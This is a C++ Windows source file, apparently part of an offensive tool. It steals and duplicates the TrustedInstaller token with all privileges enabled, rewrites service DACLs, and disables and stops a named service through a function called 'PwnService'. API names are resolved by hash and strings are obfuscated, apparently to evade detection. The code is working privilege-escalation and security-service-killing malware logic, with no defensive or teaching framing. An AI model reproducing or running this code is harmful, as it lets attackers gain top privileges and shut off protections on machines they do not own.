#include "pch.h"
#include "ti_token.h"
#include "token_utils.h"
#include <tlhelp32.h>
#include <winsvc.h>
#include <aclapi.h>

#include "api_resolver.h"
#include "obfuscated_string.h"

namespace {

constexpr rpc::api::ObfuscatedAscii kTrustedInstallerService{
    "TrustedInstaller"};
constexpr rpc::api::ObfuscatedAscii kTrustedInstallerProcess{
    "TrustedInstaller.exe"};

DWORD GetPidByName(const std::wstring& processName) {
    const auto createToolhelp32Snapshot =
        rpc::api::Resolve<decltype(&CreateToolhelp32Snapshot)>(
            rpc::api::H_CreateToolhelp32Snapshot);
    const auto process32FirstW =
        rpc::api::Resolve<decltype(&Process32FirstW)>(
            rpc::api::H_Process32FirstW);
    const auto process32NextW =
        rpc::api::Resolve<decltype(&Process32NextW)>(
            rpc::api::H_Process32NextW);
    const auto closeHandle =
        rpc::api::Resolve<decltype(&CloseHandle)>(rpc::api::H_CloseHandle);
    if (createToolhelp32Snapshot == nullptr ||
        process32FirstW == nullptr ||
        process32NextW == nullptr ||
        closeHandle == nullptr) {
        return 0;
    }

    PROCESSENTRY32W pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32W);
    HANDLE hSnapshot = createToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) return 0;
    DWORD pid = 0;
    if (process32FirstW(hSnapshot, &pe32)) {
        do {
            if (processName == pe32.szExeFile) {
                pid = pe32.th32ProcessID;
                break;
            }
        } while (process32NextW(hSnapshot, &pe32));
    }
    closeHandle(hSnapshot);
    return pid;
}

bool StartTrustedInstallerService() {
    const auto openSCManagerW =
        rpc::api::Resolve<decltype(&OpenSCManagerW)>(
            rpc::api::H_OpenSCManagerW);
    const auto openServiceW =
        rpc::api::Resolve<decltype(&OpenServiceW)>(rpc::api::H_OpenServiceW);
    const auto queryServiceStatusEx =
        rpc::api::Resolve<decltype(&QueryServiceStatusEx)>(
            rpc::api::H_QueryServiceStatusEx);
    const auto startServiceW =
        rpc::api::Resolve<decltype(&StartServiceW)>(rpc::api::H_StartServiceW);
    const auto closeServiceHandle =
        rpc::api::Resolve<decltype(&CloseServiceHandle)>(
            rpc::api::H_CloseServiceHandle);
    const auto sleep =
        rpc::api::Resolve<decltype(&Sleep)>(rpc::api::H_Sleep);
    if (openSCManagerW == nullptr ||
        openServiceW == nullptr ||
        queryServiceStatusEx == nullptr ||
        startServiceW == nullptr ||
        closeServiceHandle == nullptr ||
        sleep == nullptr) {
        return false;
    }

    SC_HANDLE hSCManager = openSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
    if (!hSCManager) return false;

    const std::wstring serviceName =
        rpc::api::DecodeWideString(kTrustedInstallerService);
    SC_HANDLE hService = openServiceW(
        hSCManager,
        serviceName.c_str(),
        SERVICE_START | SERVICE_QUERY_STATUS);
    if (!hService) {
        closeServiceHandle(hSCManager);
        return false;
    }

    SERVICE_STATUS_PROCESS ssp;
    DWORD bytesNeeded;
    if (queryServiceStatusEx(
        hService,
        SC_STATUS_PROCESS_INFO,
        (LPBYTE)&ssp,
        sizeof(SERVICE_STATUS_PROCESS),
        &bytesNeeded)) {
        if (ssp.dwCurrentState != SERVICE_RUNNING) {
            startServiceW(hService, 0, NULL);
            sleep(2000);
        }
    }

    closeServiceHandle(hService);
    closeServiceHandle(hSCManager);
    return true;
}

} // namespace

HANDLE GetTrustedInstallerToken() {
    if (!StartTrustedInstallerService()) {
        return NULL;
    }

    const std::wstring processName =
        rpc::api::DecodeWideString(kTrustedInstallerProcess);
    DWORD pid = GetPidByName(processName);
    if (pid == 0) {
        return NULL;
    }

    const auto openProcess =
        rpc::api::Resolve<decltype(&OpenProcess)>(rpc::api::H_OpenProcess);
    const auto openProcessToken =
        rpc::api::Resolve<decltype(&OpenProcessToken)>(
            rpc::api::H_OpenProcessToken);
    const auto duplicateTokenEx =
        rpc::api::Resolve<decltype(&DuplicateTokenEx)>(
            rpc::api::H_DuplicateTokenEx);
    const auto closeHandle =
        rpc::api::Resolve<decltype(&CloseHandle)>(rpc::api::H_CloseHandle);
    if (openProcess == nullptr ||
        openProcessToken == nullptr ||
        duplicateTokenEx == nullptr ||
        closeHandle == nullptr) {
        return NULL;
    }

    HANDLE hProcess = openProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
    if (!hProcess) return NULL;

    HANDLE hToken = NULL;
    openProcessToken(hProcess, TOKEN_DUPLICATE | TOKEN_QUERY, &hToken);

    HANDLE hNewToken = NULL;
    if (hToken) {
        duplicateTokenEx(
            hToken,
            MAXIMUM_ALLOWED,
            NULL,
            SecurityImpersonation,
            TokenPrimary,
            &hNewToken);

        if (hNewToken) {
            EnableAllPrivilegesForToken(hNewToken);
        }
        closeHandle(hToken);
    }

    closeHandle(hProcess);
    return hNewToken;
}

bool GrantSystemFullAccess(const std::wstring& serviceName) {
    bool result = false;
    SC_HANDLE hSCManager = NULL;
    SC_HANDLE hService = NULL;
    PACL pOldDACL = NULL;
    PACL pNewDACL = NULL;
    PSECURITY_DESCRIPTOR pSD = NULL;
    PSID pSidSystem = NULL;
    SID_IDENTIFIER_AUTHORITY SIDAuthNT = SECURITY_NT_AUTHORITY;
    EXPLICIT_ACCESS ea = { 0 };
    DWORD dwRes = 0;

    const auto openSCManagerW =
        rpc::api::Resolve<decltype(&OpenSCManagerW)>(
            rpc::api::H_OpenSCManagerW);
    const auto openServiceW =
        rpc::api::Resolve<decltype(&OpenServiceW)>(rpc::api::H_OpenServiceW);
    const auto getSecurityInfo =
        rpc::api::Resolve<decltype(&GetSecurityInfo)>(
            rpc::api::H_GetSecurityInfo);
    const auto allocateAndInitializeSid =
        rpc::api::Resolve<decltype(&AllocateAndInitializeSid)>(
            rpc::api::H_AllocateAndInitializeSid);
    const auto setEntriesInAclW =
        rpc::api::Resolve<decltype(&SetEntriesInAclW)>(
            rpc::api::H_SetEntriesInAclW);
    const auto setSecurityInfo =
        rpc::api::Resolve<decltype(&SetSecurityInfo)>(
            rpc::api::H_SetSecurityInfo);
    const auto freeSid =
        rpc::api::Resolve<decltype(&FreeSid)>(rpc::api::H_FreeSid);
    const auto localFree =
        rpc::api::Resolve<decltype(&LocalFree)>(rpc::api::H_LocalFree);
    const auto closeServiceHandle =
        rpc::api::Resolve<decltype(&CloseServiceHandle)>(
            rpc::api::H_CloseServiceHandle);
    if (openSCManagerW == nullptr ||
        openServiceW == nullptr ||
        getSecurityInfo == nullptr ||
        allocateAndInitializeSid == nullptr ||
        setEntriesInAclW == nullptr ||
        setSecurityInfo == nullptr ||
        freeSid == nullptr ||
        localFree == nullptr ||
        closeServiceHandle == nullptr) {
        return false;
    }

    hSCManager = openSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
    if (!hSCManager) {
        return false;
    }

    hService = openServiceW(hSCManager, serviceName.c_str(), READ_CONTROL | WRITE_DAC);
    if (!hService) {
        goto CleanupAccess;
    }

    if (getSecurityInfo(
        hService,
        SE_SERVICE,
        DACL_SECURITY_INFORMATION,
        NULL,
        NULL,
        &pOldDACL,
        NULL,
        &pSD) != ERROR_SUCCESS) {
        goto CleanupAccess;
    }

    if (!allocateAndInitializeSid(
        &SIDAuthNT,
        1,
        SECURITY_LOCAL_SYSTEM_RID,
        0, 0, 0, 0, 0, 0, 0,
        &pSidSystem)) {
        goto CleanupAccess;
    }

    ea.grfAccessPermissions = SERVICE_ALL_ACCESS;
    ea.grfAccessMode = GRANT_ACCESS;
    ea.grfInheritance = NO_INHERITANCE;
    ea.Trustee.TrusteeForm = TRUSTEE_IS_SID;
    ea.Trustee.TrusteeType = TRUSTEE_IS_USER;
    ea.Trustee.ptstrName = (LPTSTR)pSidSystem;

    dwRes = setEntriesInAclW(1, &ea, pOldDACL, &pNewDACL);
    if (dwRes != ERROR_SUCCESS) {
        goto CleanupAccess;
    }

    if (setSecurityInfo(
        hService,
        SE_SERVICE,
        DACL_SECURITY_INFORMATION,
        NULL,
        NULL,
        pNewDACL,
        NULL) != ERROR_SUCCESS) {
        goto CleanupAccess;
    }

    result = true;

CleanupAccess:
    if (pSidSystem) freeSid(pSidSystem);
    if (pSD) localFree(pSD);
    if (pNewDACL) localFree(pNewDACL);
    if (hService) closeServiceHandle(hService);
    if (hSCManager) closeServiceHandle(hSCManager);
    return result;
}

void PwnService(const std::wstring& serviceName) {
    const auto openSCManagerW =
        rpc::api::Resolve<decltype(&OpenSCManagerW)>(
            rpc::api::H_OpenSCManagerW);
    const auto openServiceW =
        rpc::api::Resolve<decltype(&OpenServiceW)>(rpc::api::H_OpenServiceW);
    const auto changeServiceConfigW =
        rpc::api::Resolve<decltype(&ChangeServiceConfigW)>(
            rpc::api::H_ChangeServiceConfigW);
    const auto controlService =
        rpc::api::Resolve<decltype(&ControlService)>(
            rpc::api::H_ControlService);
    const auto closeServiceHandle =
        rpc::api::Resolve<decltype(&CloseServiceHandle)>(
            rpc::api::H_CloseServiceHandle);
    if (openSCManagerW == nullptr ||
        openServiceW == nullptr ||
        changeServiceConfigW == nullptr ||
        controlService == nullptr ||
        closeServiceHandle == nullptr) {
        return;
    }

    SC_HANDLE hSCManager = openSCManagerW(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (!hSCManager) return;

    SC_HANDLE hService = openServiceW(hSCManager, serviceName.c_str(), SERVICE_ALL_ACCESS);

    if (hService) {
        changeServiceConfigW(
            hService,
            SERVICE_NO_CHANGE,
            SERVICE_DISABLED,
            SERVICE_NO_CHANGE,
            NULL, NULL, NULL, NULL, NULL, NULL, NULL);

        SERVICE_STATUS status;
        controlService(hService, SERVICE_CONTROL_STOP, &status);
        closeServiceHandle(hService);
    }
    closeServiceHandle(hSCManager);
}
